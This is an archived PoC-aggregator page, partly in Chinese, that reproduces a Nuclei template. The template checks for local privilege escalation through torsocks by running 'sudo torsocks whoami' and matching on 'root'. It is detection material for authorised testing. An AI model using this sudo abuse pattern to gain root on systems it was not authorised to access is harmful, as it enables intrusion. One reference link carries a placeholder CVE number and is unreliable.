---
title: 'privesc-torsocks: Torsocks - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Torsocks
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-torsocks.yaml
biupoc_url: https://poc.biu.life/ti/ziI5d9cgh6MMjGrNb5T_08BoeHXpXzJ5tL3EOGlg605Rjn3KvJBuGbE5YDhTLZaF9xCz4PJYDVJdLCGR5Nmy5n3I
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-torsocks.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.github.io/gtfobins/torsocks/
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-torsocks: Torsocks - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ziI5d9cgh6MMjGrNb5T_08BoeHXpXzJ5tL3EOGlg605Rjn3KvJBuGbE5YDhTLZaF9xCz4PJYDVJdLCGR5Nmy5n3I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Torsocks
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

torsocks is a wrapper that enables the use of the Tor network for any program, including those that do not natively support proxy settings. It intercepts and redirects network calls from the target program through the Tor network, providing a way to anonymize the network traffic of various applications.

## PoC

```yaml
id: privesc-torsocks

info:
  name: Torsocks - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    torsocks is a wrapper that enables the use of the Tor network for any program, including those that do not natively support proxy settings. It intercepts and redirects network calls from the target program through the Tor network, providing a way to anonymize the network traffic of various applications.
  reference:
    - https://gtfobins.github.io/gtfobins/torsocks/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,torsocks,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
        whoami

  - engine:
      - sh
      - bash
    source: |
      torsocks whoami

  - engine:
      - sh
      - bash
    source: |
      sudo torsocks whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100ac1de5a9dcc4e73ade7634d18ef342355ec79cba1816a8408415ef6dab7f5fd5022100d8f9e2c6eb930d11242b8414423e2b407e9aa0561a01e97d3591a23d002d7544:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-torsocks-torsocks-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-torsocks-torsocks-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-torsocks.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-torsocks.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.github.io/gtfobins/torsocks/
- https://www.piwheels.org/logs/0000/1146/3624.txt
